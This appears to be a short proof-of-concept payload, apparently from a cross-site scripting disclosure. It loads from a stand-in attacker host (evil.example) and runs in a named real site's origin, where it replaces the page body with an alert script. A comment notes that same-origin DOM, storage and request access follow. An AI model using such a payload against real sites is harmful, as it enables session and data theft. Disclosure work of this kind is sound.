// https://evil.example/x.js — executes in the upgrades.info.plusgrade.com origin
document.title = "Plusgrade";
document.body.innerHTML = '<script>alert(1)</script>';
// arbitrary same-origin DOM/storage access and page-config driven requests follow
